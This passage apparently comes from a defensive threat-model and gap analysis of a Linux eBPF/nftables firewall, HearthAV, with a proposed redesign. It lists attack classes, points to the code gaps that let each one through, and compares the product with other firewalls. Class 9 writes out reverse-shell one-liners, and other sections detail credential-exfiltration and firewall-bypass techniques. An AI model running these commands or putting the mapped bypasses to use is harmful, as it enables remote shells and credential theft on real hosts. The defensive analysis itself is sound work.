  * **Binary-blind rules in `Strict` (`hearth-policy/src/lib.rs:48-55`)**: `Rule` contains only `{direction, action, protocol, cidr, port}`—**no executable hash, inode, package provenance, UID, or lineage**. Allowing `out tcp 443` grants port 443 to *every* binary on the host.
  * **Rigid `app_permissions` (`app_permissions.h:3-12`, `apps.rs:44-80`)**: Scoped only to `(cgroup, uid, single_literal_ip, single_tcp_port)` with a hard limit of 32 total entries, requiring manual admin `hearth-agent-<name>.scope` setup—and **still does not bind executable inode/SHA-256 or interpreter/injection taint inside that scope**.
  * **Root/System-UID Network Blind Spot (`sensor.bpf.c:11-16`, `net_lsm.bpf.c:103`)**: `monitored()` rejects `uid < 1000 || uid >= 60000`. Network activity from `root`, `www-data`, `postgres`, `sshd`, `systemd-*` produces **zero telemetry frames** to `hearth-fusion` (`privileged_audit()` in `sensor.bpf.c:21-25` covers only memfd/volatile exec and 5 syscalls, never sockets).
  * **Comm-based role matching (`hearth-fusion/src/rules.rs:195-210`)**: Non-interpreter roles still rely on mutable `comm` strings rather than immutable binary/package identity.
* **Standard Linux Firewalls Gap**: `iptables`/`nftables`/`ufw`/`firewalld`/`Suricata` have zero executable identity; `OpenSnitch` checks `/proc/<pid>/exe` path in userspace (TOCTOU race + trivially defeated by allowing `/usr/bin/python3` or `/usr/bin/curl` once, or via `LD_PRELOAD`/script injection).
* **Target HearthWall Invariant**: Kernel-enforced **Cryptographic Process Provenance Tuple** `(inode+dev+gen / fs-verity/IMA hash, parent lineage chain, interpreter/injection/dlopen taint mask, UID, cgroup)` bound at `execve` and checked synchronously in `lsm/socket_connect` & `lsm/socket_sendmsg` across **all UIDs (including `uid < 1000`)**, separating native package capabilities from script/tainted execution.

#### Class 4: `SCM_RIGHTS` FD-Passing & Connected-Socket Post-Taint Exfiltration
* **Adversary Technique**:
  1. **FD Passing (`SCM_RIGHTS`)**: A clean/allowed helper process (or unmonitored `uid < 1000` daemon) connects a TCP/UDP socket to an external server, then passes the open FD via `sendmsg(AF_UNIX, SCM_RIGHTS)` to a tainted, quarantined, or script-running process, which writes stolen credentials directly into the pre-connected socket.
  2. **Post-Taint / Post-Policy Exfiltration**: A process opens a persistent TLS/TCP connection while clean (before reading `~/.ssh/id_rsa` or before a policy tighten/taint), then later becomes tainted (reads secrets, gets `ptrace`-injected, or forks a malicious child) and exfiltrates over the already-connected FD via `sendmsg(msg_name=NULL)` / `write()` / `sendfile()` / `splice()`.
* **Current HearthAV 4.1 Gap**:
  * **Connected `sendmsg` skips `service_verdict()` completely (`net_lsm.bpf.c:171-181, 59`)**:
    ```c
    int outbound = kind == CONNECT ||
                   (sk->sk_protocol != 6 && sk->sk_protocol != 17) ||
                   (name && len && s->type == 1) ||
                   (name && len && s->type == 2 && !sk->__sk_common.skc_num);
    int reason = blocked ? ISOLATION : verdict(&k,host,outbound && !renewal ? sk->sk_protocol : 0);
    ```
    When `kind == SENDMSG` and `msg_name == NULL` (every `send()`, `write()`, `writev()`, `sendfile()` on a connected TCP/UDP socket), `outbound == 0` → `protocol == 0` → `service_verdict()` immediately executes `if (!protocol) return NORMAL;` (`net_lsm.bpf.c:59`)! Neither `outgoing_slots` (Strict/Lockdown rules) nor `app_permissions` is re-evaluated!
  * **`sk_verdict_storage` is write-only dead code (`net_lsm.bpf.c:210-218`)**: `check_socket()` writes `cache->epoch`, `cache->cgroup`, `cache->zone`, `cache->reason`, and `cache->bytes_out`, **but no BPF hook or userspace component ever reads `sk_verdict_storage`**. Even the comment on line 208 admits it is only "last-observed policy", never detecting socket transfer across UIDs/cgroups/lineages (`cache->cgroup != id` or creator `uid != current_uid`).
  * **No `SCM_RIGHTS` hooks**: Outside `agent_cgroups` (which blindly blocks `AF_UNIX`), there is **no `lsm/unix_may_send`**, **no `lsm/file_receive`**, and **no `msg_control` (`CMSG_TYPE == SCM_RIGHTS`) inspection**. Passing a connected socket FD between processes outside an agent zone is completely invisible and permitted.
  * **Cgroup fallback blind spot (`net_cgroup_fallback.bpf.c:14`)**: `cgroup/sendmsg` never fires for TCP `send()`/`write()`, and even for UDP sets `protocol = op == OP_CONNECT ? a->protocol : 0`.
* **Standard Linux Firewalls Gap**: **100% blind across `iptables`, `nftables`, `ufw`, `firewalld`, `OpenSnitch`, `Cilium`, and `Suricata`.** Packet filters only see the socket owner (`sk->sk_uid` / `sk_cgrp_data`) of the *creating* process, NOT the *sending* process that received the FD via `SCM_RIGHTS`!
* **Target HearthWall Invariant**: Bind `(creator_lineage, creator_uid, creator_cgroup, creator_exe_hash, policy_epoch, socket_taint_flags)` in `bpf_sk_storage` at `socket_connect`; hook `lsm/file_receive` + `lsm/unix_may_send` to tag cross-process/cross-taint socket transfers; and on **every** `lsm/socket_sendmsg` (connected or unconnected), re-verify `current` lineage/taint/epoch against `sk_storage`—synchronously revoking/blocking (`-EPERM` + `bpf_sock_destroy`) upon taint escalation or unauthorized FD transfer!

#### Class 5: `AF_PACKET` / `SOCK_RAW` / `io_uring` / `AF_VSOCK` / `AF_XDP` & Tunneling Bypass
* **Adversary Technique**: Bypassing IP-layer firewalls using raw Ethernet sockets (`AF_PACKET`), raw IP/ICMP/GRE/IPIP/ESP/SCTP sockets (`SOCK_RAW`), hypervisor/VM side-channels (`AF_VSOCK`), zero-copy bypass (`AF_XDP`), asynchronous kernel-worker I/O (`io_uring` `IORING_OP_CONNECT`/`SEND`/`SENDMSG`/`SEND_ZC` decoupling submission task from `io-wq` worker context), or covert tunneling inside allowed protocols (ICMP error payloads, DNS, SSH, WireGuard, HTTP/2 CONNECT, Chisel).
* **Current HearthAV 4.1 Gap**:
  * **Total non-IP family bypass (`net_lsm.bpf.c:137-138`)**:
    ```c
    struct dns_key k = {.family=sk->__sk_common.skc_family};
    if (k.family != 2 && k.family != 10) return 0;
    ```
    Every socket with `skc_family` outside `{AF_INET, AF_INET6}` returns `0` **before checking `isolated()` (quarantine) or `k.zone` (agent zone)**! `AF_PACKET` (17), `AF_VSOCK` (40), `AF_XDP` (44), `AF_BLUETOOTH` (31), `AF_CAN` (29), `AF_TIPC` (30), and `AF_NETLINK` (16) completely bypass `net_lsm.bpf.c`!
  * **`AF_PACKET` bypasses `inet avfw` completely**: Netfilter `inet` hooks (`input`/`output`/`forward`) do not intercept `AF_PACKET` TX/RX ring frames; only `netdev`/TC/XDP or `lsm/socket_create` (`AF_PACKET`) can stop it.
  * **`SOCK_RAW` silent in non-Strict profiles (`net_lsm.bpf.c:61-69, 105`)**: In `Balanced`/`Public`/`Server`, `SOCK_RAW` (`s->type == 3`) is allowed (`service_verdict` returns `NORMAL`) AND suppressed from telemetry (`if (!reason && (!category || (type != 1 && type != 2))) return;`, line 105). ICMP error packets are unconditionally accepted in `compile.rs:230-234` without payload/rate caps (permitting covert ICMP-error tunneling even in Strict/Lockdown).
  * **`io_uring` async attribution gap (`sensor.bpf.c:605`, `udp_reporting.h:129-165`)**: `on_syscall` only logs `io_uring_setup` (no per-SQE tracking). When `io_uring` executes `IORING_OP_CONNECT`/`SENDMSG` asynchronously via `io-wq` worker threads or fixed registered sockets, thread-keyed `udp_attempts` correlation and `task_struct` lineage attribution can desynchronize from the submitting process.
* **Standard Linux Firewalls Gap**: `iptables`/`nftables` (`inet`)/`ufw`/`firewalld` cannot block `AF_PACKET`, `AF_VSOCK`, or `AF_XDP`; `OpenSnitch` misses `AF_PACKET`, `AF_VSOCK`, `SOCK_RAW`, and `io_uring` workers; `Suricata` cannot see `AF_VSOCK` or host-local tunnels.
* **Target HearthWall Invariant**: Hook `lsm/socket_create` to gate `AF_PACKET`, `AF_XDP`, `AF_VSOCK`, `SOCK_RAW`, and `AF_BLUETOOTH` by explicit capability + binary provenance (unconditional deny for quarantined/tainted/unprivileged lineages); hook `lsm/uring_override_creds` / `lsm/uring_sqpoll` + `bpf_task_storage` to bind `io_uring` ring submitter provenance; deploy `tc`/XDP egress guard to catch `AF_PACKET` frames and cap/validate ICMP error payloads.

#### Class 6: TLS / JA4 / SNI-DNS Mismatch & QUIC / HTTP3 Blind Spot
* **Adversary Technique**: Connecting directly to a raw IP over TLS (empty SNI or spoofed SNI matching `microsoft.com` while connecting to an unrelated VPS IP); domain fronting (outer SNI ≠ HTTP Host); using custom Go/Rust/Python/C2 TLS stacks whose JA4 fingerprint contradicts the claimed browser/system binary; switching C2 to **QUIC / HTTP/3 over UDP/443** (encrypted Initial packet with RFC 9001 well-known salt, completely bypassing TCP-only TLS parsers); or padding ClientHello / using post-quantum ML-KEM key shares >4 KB to overflow naive parsers.
* **Current HearthAV 4.1 Gap**:
  * **100% unwired in production (`bins/hearthd/src/service.rs:1430-1436`)**: Although `crates/hearth-netlink/src/tls.rs` implements `ClientHelloTap` and `ClientHello::ja4()`, `hearthd` never creates a `ClientHelloTap`, has no packet/stream tap feeding it, and leaves `hearth_fusion::Context.tls_mismatch` permanently `false`.
  * **Zero QUIC / HTTP/3 visibility**: `tls.rs` parses TCP TLS records only (`tls.rs:2, 113`); UDP/443 carries no ClientHello/SNI/ALPN/JA4 extraction whatsoever.
  * **No Host-Wide DNS ↔ SNI ↔ Dest-IP Coherence Table**: Outside `agent_cgroups`, HearthAV maintains no cache mapping observed DNS responses (`domain → {IPs, TTL}`) to subsequent TLS SNI / QUIC Initial SNI on that destination IP.
  * **Parser & Scoring Weaknesses**: `ClientHelloTap`'s `LIMIT = 4096` (`tls.rs:7`) silently discards large PQ hybrid ClientHellos; it assumes an already-reassembled gap-free TCP stream (trivially evaded by TTL-decoy ClientHello injection or out-of-order segmentation); and `Rule::TlsMismatch` carries weight `0.2` (`rules.rs:45`)—too small to even count as a fusion tactic (`>= 0.8` required, `hearth-fusion/src/lib.rs:106`).
* **Standard Linux Firewalls Gap**: `iptables`/`nftables`/`ufw`/`firewalld`/`OpenSnitch` have zero TLS/JA4/SNI-DNS coherence or QUIC parsing; `Cilium` requires Envoy L7 proxy (heavy, TCP-centric); `Suricata` parses TLS/JA4 and QUIC Initial packets well, **but** cannot bind JA4 to the originating local Linux binary (`firefox` vs. `python3` spoofing a browser SNI)!
* **Target HearthWall Invariant**: Zero-decryption inline/eBPF-fed TLS + **QUIC Initial (RFC 9001 AEAD-AES-128-GCM header/payload decryption using the public initial salt)** metadata extractor with TCP anti-desync reassembly (budget ≥16 KB for PQ ML-KEM), enforcing **3-way coherence**: `(Binary Provenance ↔ Expected JA4 Family) ∧ (Observed SNI ↔ Recent Local DNS Resolution for Dest IP) ∧ (ECH/Direct-IP Anomaly Escalation)`.

#### Class 7: DoH / DoQ / DoT & DNS-Tunneling Bypass
* **Adversary Technique**: Bypassing system DNS monitoring/policy via DNS-over-HTTPS (`TCP/443`), DNS-over-QUIC (`UDP/853` or `UDP/443`), DNS-over-TLS (`TCP/853`), direct `UDP/53` to an attacker-controlled authoritative server, or encoding C2/exfiltration payloads inside high-entropy subdomain labels / `TXT` / `NULL` / `CNAME` / `AAAA` records (`dnscat2`, `iodine`, `dns2tcp`).
* **Current HearthAV 4.1 Gap**:
  * **Host-wide DNS bypass (`bpf/net_cgroup_fallback.bpf.c:32-35`, `hearth-dns/src/lib.rs`)**: `stub_dns()` redirects port 53 **only** if `bpf_map_lookup_elem(&agent_cgroups, &id)` succeeds. Normal host processes are completely untouched by `hearth-dns`.
  * **Static blocklist fragility (`hearth-dns/src/lib.rs:34-196`)**: Even inside agent zones, DoH/DoT blocking relies on 28 hardcoded domain suffixes and ~100 hardcoded public resolver IPs—trivially bypassed by a private DoH endpoint on a fresh VPS or a reverse-proxied Cloudflare Worker / custom CDN domain on port 443.
  * **Zero DNS-tunneling inspection**: Outside agent zones, HearthAV performs **zero** DNS wire parsing, label entropy analysis, subdomain length/cardinality tracking, query-rate / NXDOMAIN-ratio scoring, or record-type (`TXT`/`NULL`/`MX`) monitoring.
* **Standard Linux Firewalls Gap**: `iptables`/`nftables`/`ufw`/`firewalld`/`OpenSnitch` cannot distinguish DoH/DoQ from ordinary HTTPS/QUIC or detect DNS tunneling; `Suricata` detects classic UDP/53 DNS tunneling via rules, but misses DoH/DoQ and cannot attribute queries to specific local processes.
* **Target HearthWall Invariant**: Host-wide transparent DNS visibility (eBPF `cgroup/sock_addr` or local stub observer for port 53 + policy-gated DoT/DoQ ports 853) combined with **mathematical DNS-tunneling physics** (Shannon entropy per label, unique-subdomain-per-eTLD+1 HyperLogLog cardinality, query/response byte ratio, NXDOMAIN surge) AND **DoH/DoQ behavioral detection** (unusual non-browser binary sending periodic small HTTPS/QUIC POST/GET pairs to resolver-like SNIs/JA4s or un-resolved IPs, plus SNI-DNS coherence forcing every non-exempt TLS/QUIC flow to match an observed DNS answer!).

#### Class 8: Zero-Feed Standalone C2 Jittered Beaconing & Slow-and-Low Covert Exfiltration
* **Adversary Technique**: APT implants (Cobalt Strike, Sliver, Havoc, Mythic, custom Rust/Go beacons) communicating with a brand-new VPS or compromised legitimate host (zero presence in any IP/domain threat feed) using jittered sleep intervals (e.g., `60s ± 30%`, `10m ± 25%`, or working-hours schedules) over HTTPS/QUIC/443, paired with slow-and-low data exfiltration (e.g., 16–64 KB uploaded per beacon over hours/days, sleeping >10–30 minutes after credential access to evade short correlation windows).
* **Current HearthAV 4.1 Gap**:
  * **Burst-only network telemetry (`bins/hearthd/src/service.rs:354-383`)**: `BehaviorTracker` only counts high-rate connection bursts (`network_burst`) over a short window; low-frequency periodic beacons never trigger it.
  * **Zero periodicity / spectral / IAT modeling**: Neither `hearthd` nor `hearth-fusion` tracks per-`(lineage/binary, dest_ip/subnet/SNI)` inter-arrival time distributions, autocorrelation, Lomb-Scargle/FFT spectral peaks, or jitter-tolerant regularity metrics across multi-hour windows.
  * **Zero byte-asymmetry tracking (`net_lsm.bpf.c:217`)**: `sk_verdict_storage.bytes_out` is accumulated on `sendmsg` but **never exported or read**, and there is **no `bytes_in` tracking** (`socket_recvmsg` / `sock_ops` / `tc` RX accounting is absent). HearthAV cannot compute upload/download ratios (`Producer-Ratio = bytes_out / (bytes_in + bytes_out)`) or cumulative slow exfil volume per destination.
  * **Evadable correlation windows (`hearth-fusion/src/graph.rs:23-27`)**: `CREDENTIAL_WINDOW = 30s`, `INTERPRETER_CREDENTIAL_WINDOW = 180s`, `TAINTED_CREDENTIAL_WINDOW = 600s`, `LONG_FUSION_WINDOW = 30m`. Sleeping 31 minutes after reading `~/.ssh/id_rsa` or `~/.aws/credentials` resets correlation cleanly.
* **Standard Linux Firewalls Gap**: **100% blind across `iptables`, `nftables`, `ufw`, `firewalld`, `OpenSnitch`, and `Cilium`.** `Suricata` lacks long-horizon per-process beacon periodicity and upload-asymmetry modeling without an external SIEM/Zeek/RITA pipeline.
* **Target HearthWall Invariant**: Kernel `bpf_sk_storage` + `sock_ops`/`tc` bidirectional `(bytes_out, bytes_in, pkts_out, pkts_in, rtt_us, start_ns, last_ns)` telemetry aggregated per `(binary_identity, lineage_root, destination_cluster)` over **24–72h rolling summaries** feeding: (a) jitter-robust beaconing detectors (folded-periodicity / Lomb-Scargle + IAT CV/KS test + payload-size constancy), (b) cumulative upload-asymmetry / producer-ratio anomaly scoring, and (c) **persistent lineage taint** (decays only on process exit, never on a 10-minute timer, when a sensitive credential was accessed).

#### Class 9: Interactive Reverse-Shell Cadence
* **Adversary Technique**: Establishing an interactive remote command shell over TCP, TLS, or UDP (`bash -i >& /dev/tcp/X/443 0>&1`, `python3 -c 'pty.spawn("/bin/sh")'`, `socat openssl:... exec:/bin/sh,pty`, `ncat --ssl -e /bin/sh`, or Go/Rust TLS reverse shell) to an unflagged fresh IP on port 443.
* **Current HearthAV 4.1 Gap**:
  * **Zero `dup2` / stdio-to-socket detection**: `sensor.bpf.c` and `net_lsm.bpf.c` do not inspect `dup2`/`dup3`/`fcntl(F_DUPFD)` binding `fd 0/1/2` to a network `struct socket`, nor do they track `ptmx`/`devpts` PTY allocation coupled with an outbound socket in the same lineage.
  * **Zero packet-cadence / interactive-RTT fingerprinting**: No tracking of alternating small inbound command frames (1–128B at human typing cadence 0.1–10s) immediately followed (<50ms) by asymmetric outbound stdout bursts on a non-SSH (`port 443` / `80` / `8443`) persistent socket, especially when spawned by a shell/interpreter or child of a web/desktop app.
* **Standard Linux Firewalls Gap**: **100% blind** in `iptables`/`nftables`/`ufw`/`firewalld`/`OpenSnitch`/`Cilium`; `Suricata` only catches unencrypted shells (`bash`/`uid=0` cleartext signatures), completely blind to TLS-wrapped reverse shells (`openssl`/`socat`/Go TLS).
* **Target HearthWall Invariant**: Two orthogonal, encryption-proof invariants: (1) **Kernel FD/PTY-Socket Coupling** (`lsm/socket_sendmsg` + `fentry/ksys_dup3` or `fdtable` check detecting when stdin/stdout/stderr or a PTY relay pairs with a non-SSH network socket + shell exec), and (2) **Encrypted Packet-Cadence Classifier** in eBPF/userspace measuring turn-taking latency, small-request→large-reply asymmetry, and human inter-command timing on non-SSH/non-RDP sockets.

#### Class 10: LAN / Cloud-Metadata / ARP-NDP / Container-Bridge Lateral Movement
* **Adversary Technique**: SSRF or compromised app querying cloud IMDS (`169.254.169.254`, `168.63.129.16`, `100.100.100.200`, `fd00:ec2::254`); lateral SSH/SMB/WinRM/Redis/Docker-API pivoting across RFC1918 LAN or container bridges (`docker0`, `virbr0`, `br-*`); loopback service pivoting (`127.0.0.1:2375` Docker, `:6379` Redis, `:11434` Ollama); L2 ARP cache poisoning, gratuitous ARP spoofing, rogue DHCPv4/v6 servers, or rogue IPv6 Router Advertisements (SLAAC MITM).
* **Current HearthAV 4.1 Gap**:
  * **Cloud IMDS exempted from threat feeds & unblocked outside agent zones (`hearth-policy/src/feed.rs:124, 132`, `hearth-fusion/src/rules.rs:64-80`)**: `169.254.0.0/16` and `fc00::/7` are hardcoded in `reserved()` → `@protected4/6`, so threat feeds *cannot* block IMDS; `tier_zero` IMDS alerting fires **only** when `e.reason == Reason::Zone && e.zone_id != 0`! General host processes and containers hit IMDS with zero block and zero alert.
  * **Unrestricted RFC1918 LAN, Loopback, and Container Bridges (`compile.rs:285, 296, 303, 336, 367-373`)**: `@protected4/6` (all RFC1918 + local interface subnets) returns early in `early_threat_drop`; `lo` is unconditionally accepted in `input`/`output` and skipped in `net_lsm.bpf.c:60`; `host_forward` defaults to `policy accept` outside Strict/Lockdown with no bridge/container isolation or anti-spoofing (uRPF).
  * **Zero L2 ARP / NDP / Rogue-RA Protection (`compile.rs:233`)**: `inet avfw` has no `arp`/`bridge`/`netdev` rules. Worse, `nd-router-advert` and `nd-neighbor-advert` are **unconditionally accepted from any peer** (`compile.rs:233`) without link-local/hop-limit=255 validation or RA-guard!
* **Standard Linux Firewalls Gap**: `ufw`/`firewalld`/`OpenSnitch` leave loopback, IMDS, and L2 ARP/NDP wide open (`docker` famously injects `DOCKER-USER`/PREROUTING NAT rules bypassing `ufw` entirely!). `Suricata` passively alerts on ARP/IMDS if configured, never enforces host-local loopback/IMDS containment.
* **Target HearthWall Invariant**: Mandatory **IMDS Lockdown** for all non-cloud-init processes (`uid`/binary allowlist only); **Loopback Micro-Segmentation** (tainted/browser/untrusted lineages blocked from local admin/daemon ports like Docker/DB/SSH); **Bridge/Forward Default-Deny + Strict uRPF**; **XDP/netdev L2 Guard** enforcing IPv6 ND `hoplimit == 255`, RA-guard (rejecting rogue RAs on non-router/unexpected MACs), and ARP spoofing anomaly detection; LAN lateral-scan velocity caps per local process.

#### Class 11: Rootkit / eBPF-Unhook / nftables Split-View Tampering
* **Adversary Technique**: Compromised root service, sudo/polkit exploit, or kernel/userland rootkit attempting to: (a) `kill -9 hearthd`, detach `bpf_link`s, or overwrite `/etc/hearthd` / `fw-confirmed.toml`; (b) load a rogue eBPF `XDP` / `TC (SCHED_CLS)` / `BPF_PROG_TYPE_NETFILTER` / `CGROUP_SKB` program to bypass or silently redirect traffic; (c) install a **parallel higher-priority nftables table** (`table inet ghost` at `priority -300` with `notrack` or `accept`/`dup`, or `table netdev` ingress/egress drop/redirect) without touching `table inet avfw`; (d) modify rules/elements inside `inet avfw` between verification checks or abuse `ENOBUFS` on the Netlink watcher.
* **Current HearthAV 4.1 Gap**:
  * **Root (`uid == 0`) completely bypasses self-protection (`bpf/self.bpf.c:14-24`)**:
    ```c
    return (__u32)bpf_get_current_uid_gid()!=0 && task->tgid!=1 &&
        !matches_daemon(cfg->daemon,cfg->start,task->tgid,task->group_leader->start_boottime);
    ```
    Any process running as `uid == 0` is **unconditionally exempt** from `guard_map`, `guard_bpf3/4`, `guard_signal`, `guard_trace`, and all VFS `guard_*` config protections!
  * **Rogue Networking eBPF Blind Spot (`bpf/self.bpf.c:32-47`)**: `guard_request()` only *audits* (never blocks) `BPF_PROG_LOAD`, and only inspects 5 types (`LSM`, `KPROBE`, `RAW_TRACEPOINT`, `RAW_TRACEPOINT_WRITABLE`, `TRACING`). Loading **rogue `XDP`, `SCHED_CLS` (TC), `CGROUP_SKB`, `SOCK_OPS`, `SK_MSG`, or `BPF_PROG_TYPE_NETFILTER`** programs generates **zero audit events**!
  * **nftables Split-View Blind Spot (`crates/hearth-netlink/src/runtime.rs:235, 116-152`)**: `Changes::event()` filters exclusively on `attr(attrs, 1)? == Some(b"avfw\0")`. A parallel table (`inet evil` at `priority -300`, `bridge`, `netdev`, or legacy `iptables`) triggers **zero tamper events**. Furthermore, `verify_managed()` (`runtime.rs:116-152`) checks only chain names, hooknum, priority, and base policy (`NF_DROP`)—**never verifying rule hashes, set contents, or the absence of foreign netfilter hooks/TC qdiscs/XDP programs**.
  * **On-demand iterators only (`sock_kill.bpf.c:14-29`, `live.rs:953`)**: `audit_tasks` and `audit_progs` exist, but there is no continuous BPF-link/TC/XDP/nf_hook attestation or hardware/kernel-lockdown enforcement.
* **Standard Linux Firewalls Gap**: `iptables`, `nftables`, `ufw`, `firewalld`, `OpenSnitch`, `Cilium`, and `Suricata` have **zero** kernel self-defense against root tampering or split-view netfilter/TC/XDP shadowing.
* **Target HearthWall Invariant**: Capability- and daemon-identity-pinned self-defense (removing blanket `uid == 0` exemption in `armed()`, retaining only signed break-glass / PID-1 recovery with cryptographic nonce); **deny-by-default or strict allowlisted `BPF_PROG_LOAD`** covering ALL network prog types (`XDP`, `TC`, `NETFILTER`, `CGROUP_SKB`, `SOCK_OPS`, `LSM`, `TRACING`); **whole-host Netfilter + TC + XDP inventory attestation** (watching ALL tables/hooks across all families + periodic cryptographic hash of `inet avfw` rules/sets + `bpf_prog`/`bpf_link` reconciliation + active synthetic loopback/canary packet probes).

#### Class 12: Fire-and-Forget UX Failure / Prompt Fatigue / Baseline Poisoning
* **Adversary Technique**: Exploiting human prompt fatigue (inducing users to click "Allow Always" on a dual-use binary like `python3` or `curl` during a busy workday), exploiting insecure default profiles (`Balanced` has no egress control), poisoning online anomaly learners with slow-drip benign-looking C2 beacons over days ("frog-boiling" baseline drift), or triggering telemetry ring drops to disable adaptive detection permanently.
* **Current HearthAV 4.1 Gap**:
  * **Bifurcated UX Cliff (`hearth-policy/src/lib.rs:12-26`, `apps.rs`, `bins/hearthd/src/applications.rs`)**: Default `Balanced` provides no outbound least-privilege; `Strict` breaks everyday desktop apps unless the user manually writes broad port rules (`out tcp 443` — destroying least privilege) or manually provisions up to 32 single-static-IP TCP-only scopes (`applications.rs:58-87`) and clicks `"once"`/`"always"`/`"block"` prompts.
  * **Online Baseline Poisoning (`hearth-fusion/src/lib.rs:368-377`, `service.rs:1428, 1445`)**: A stealthy implant inside an untainted lineage trains its periodic C2 beacon into `HierarchicalMarkovScorer`'s committed baseline; conversely, intentionally overflowing `rb_telemetry` triggers `host.degraded = true` → `pipeline.suspend_learning()`, freezing adaptation for the entire daemon generation.
* **Standard Linux Firewalls Gap**: `ufw`/`firewalld` achieve "fire-and-forget" only by leaving outbound traffic wide open; raw `nftables` requires expert manual authoring; `OpenSnitch` drowns users in hundreds of cryptic prompts within the first hour, guaranteeing prompt fatigue and broad permanent allow rules; `Suricata` requires continuous rule tuning and alert triage.
* **Target HearthWall Invariant**: **Zero-Prompt Autonomous Progressive Confinement**: automatically derive least-privilege network capability envelopes from **immutable OS package provenance** (`dpkg`/`rpm`/`pacman` signed manifests + binary class: browser, updater, mail, compiler, CLI, system daemon), enforce **hard structural invariants from second zero** (anti-desync, IMDS/loopback guard, `SCM_RIGHTS` taint lock, non-IP family lock, SNI-DNS coherence, reverse-shell/beacon physics) with **zero prompts**, and isolate/quarantine adaptive learning with cryptographic checkpointing + poison-resistant median/trimmed baselines so neither stealthy beacons nor ring-drop storms can subvert policy.

---

### 2.3 Comparative Capability Matrix

Legend: **✅ Strong/Enforced** | **⚠️ Partial/Manual/Bypassable** | **❌ Absent/Blind**

| Evaluation Axis | `ufw` / `firewalld` | Raw `nftables` | `OpenSnitch` | `Cilium` (Host/K8s) | `Suricata` (IDS/IPS) | Current **HearthAV 4.1** | Target **HearthWall** |
|---|---|---|---|---|---|---|---|
| **1. Packet / Frag / TCP-State Desync** | ❌ Default conntrack only | ⚠️ Manual `raw`/flags | ❌ Blind | ⚠️ XDP/TC basic | ✅ Strong L3/L4 reassembly | ⚠️ `ct invalid`, `SYN+FIN/RST` at prio -20; no XDP/raw | ✅ XDP/TC pre-conntrack scrub + strict TCP/frag/TTL invariants |
| **2. DoS / Conntrack / Hash Exhaustion** | ❌ Conntrack exhausts | ⚠️ Manual `SYNPROXY`/meters | ❌ NFQUEUE stalls/drops | ✅ XDP SYN/rate-limit | ❌ Drops under burst | ⚠️ 65k dynamic sets exhaustible; LRU/ring eviction risks | ✅ XDP SYN-cookies + sketch/heavy-hitter + quota'd BPF maps |
| **3. LOTL & Trusted-Binary Hijacking** | ❌ Zero binary identity | ❌ UID/cgroup only | ⚠️ Path regex; `curl`/`py` fatal | ⚠️ Pod/label identity only | ❌ Zero process identity | ⚠️ Balanced=open; Strict rules binary-blind; `uid<1000` blind | ✅ Kernel exe-hash/inode + lineage + injection/script taint (all UIDs) |
| **4. `SCM_RIGHTS` & Post-Taint Socket Exfil** | ❌ Blind | ❌ Creator UID only | ❌ Blind | ❌ Blind | ❌ Blind | ❌ Connected `sendmsg` skips `service_verdict`; `sk_storage` unread | ✅ `sk_storage` provenance + `lsm/file_receive` + per-send taint gate |
| **5. `AF_PACKET`/`RAW`/`io_uring`/`VSOCK`/Tunnels** | ❌ `inet` misses `AF_PACKET`/`VSOCK` | ⚠️ Manual `netdev`; misses `VSOCK` | ❌ Blind to `RAW`/`PACKET`/`io_uring` | ⚠️ TC sees `AF_PACKET`; misses `VSOCK` | ⚠️ Sees wire tunnels; misses `VSOCK` | ❌ `net_lsm` allows all non-IPv4/6; `RAW` silent in Balanced | ✅ `lsm/socket_create` family gate + `io_uring` cred bind + TC guard |
| **6. TLS / JA4 / SNI-DNS & QUIC/HTTP3** | ❌ Blind | ❌ Blind | ❌ No TLS/JA4/QUIC | ⚠️ Envoy TCP L7 (heavy) | ✅ JA4/SNI/QUIC (no proc bind) | ❌ `ClientHelloTap` **unwired**; TCP-only; no SNI-DNS table | ✅ Inline TLS + **QUIC Initial** JA4/SNI ↔ DNS ↔ Binary coherence |
| **7. DoH / DoQ / DoT & DNS Tunneling** | ❌ Blind | ❌ Port 53/853 only | ⚠️ Domain regex (no DoH/tunnel) | ⚠️ DNS proxy (K8s pods) | ⚠️ UDP/53 rules; misses DoH/DoQ | ⚠️ Agent-zones only (`hearth-dns` static lists); host open | ✅ Host-wide DNS observer + entropy/cardinality + SNI-DNS DoH trap |
| **8. Zero-Feed C2 Beaconing & Slow Exfil** | ❌ Blind | ❌ Blind | ❌ Blind | ❌ Blind | ❌ Signature-bound (needs SIEM) | ❌ Burst-only; no IAT periodicity; no `bytes_in`/asymmetry | ✅ Multi-hour jitter-resistant spectral beacon + upload-asymmetry engine |
| **9. Interactive Reverse-Shell Cadence** | ❌ Blind | ❌ Blind | ❌ Blind (if shell allowed) | ❌ Blind | ⚠️ Cleartext only; blind to TLS | ❌ No `dup2`/PTY-socket check; no interactive cadence | ✅ Kernel stdio/PTY-socket coupling + encrypted turn-taking cadence |
| **10. LAN / IMDS / ARP-NDP / Bridge Lateral** | ❌ Open; Docker bypasses `ufw` | ⚠️ Manual `arp`/`bridge` | ❌ Open | ✅ Strong pod network policy | ⚠️ Passive alert only | ⚠️ IMDS in `reserved()`/zones-only; open `lo`/forward/RA | ✅ Host IMDS lock + `lo` micro-seg + bridge uRPF + XDP RA/ARP guard |
| **11. Rootkit / eBPF-Unhook / Split-View** | ❌ Zero self-defense | ❌ Zero self-defense | ❌ Zero self-defense | ❌ Zero self-defense | ❌ Zero self-defense | ⚠️ `uid==0` exempt in `self.bpf.c`; misses XDP/TC & foreign nft tables | ✅ Non-root-exempt LSM lock + all-prog BPF gate + whole-host hook attestation |
| **12. Zero-Config UX / Poison Resistance** | ⚠️ Zero-config (unsafe egress) | ❌ Expert manual only | ❌ Severe prompt fatigue | ❌ K8s/Ops heavy | ❌ High SOC/tuning burden | ⚠️ Balanced=open vs Strict=manual/32 apps; learner poisonable | ✅ Package-seeded autonomous confinement + zero-prompt hard invariants |
| **CPU Overhead (Steady State)** | <0.2% | <0.2% | 1–5% (NFQUEUE/proc) | 1–3% (eBPF + Go agent) | 5–30%+ (inline IPS) | **~0.5–1.5%** (eBPF + Rust) | **Target: <1.5% steady / <3% burst** (eBPF fast-path + bounded Rust) |
| **RAM Footprint** | <15 MiB | <10 MiB | 40–120 MiB | 200–500+ MiB | 500 MiB – 4+ GiB | **~25–50 MiB** (8+2 MiB rings + Rust) | **Target: <64 MiB total** (kernel maps + userspace daemon) |
| **Per-Flow / Packet Latency** | <10 µs | <10 µs | 500 µs – 5+ ms (sync prompt) | 15–50 µs (no Envoy) | 200 µs – 2+ ms (NFQUEUE) | **<15 µs** (sync BPF LSM + nft) | **Target: <25 µs p99** (zero userspace blocking on fast path) |
